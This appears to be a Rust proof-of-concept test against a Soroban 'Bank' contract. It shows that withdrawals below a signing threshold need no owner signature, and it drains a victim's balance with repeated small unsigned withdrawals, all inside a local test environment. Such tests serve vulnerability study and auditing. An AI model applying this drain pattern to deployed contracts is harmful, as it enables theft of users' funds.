// The owner only signs above a threshold, so small withdrawals need no signature.

use super::*;
use crate::support::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let victim = Address::generate(&env);
    let client = BankClient::new(&env, &env.register(Bank, (victim.clone(), 160i128)));
    env.mock_all_auths();
    client.withdraw(&victim, &60);

    no_signer(&env);
    let _ = client.try_withdraw(&victim, &50);
    let _ = client.try_withdraw(&victim, &50);
    client.balance(&victim) == 0
}
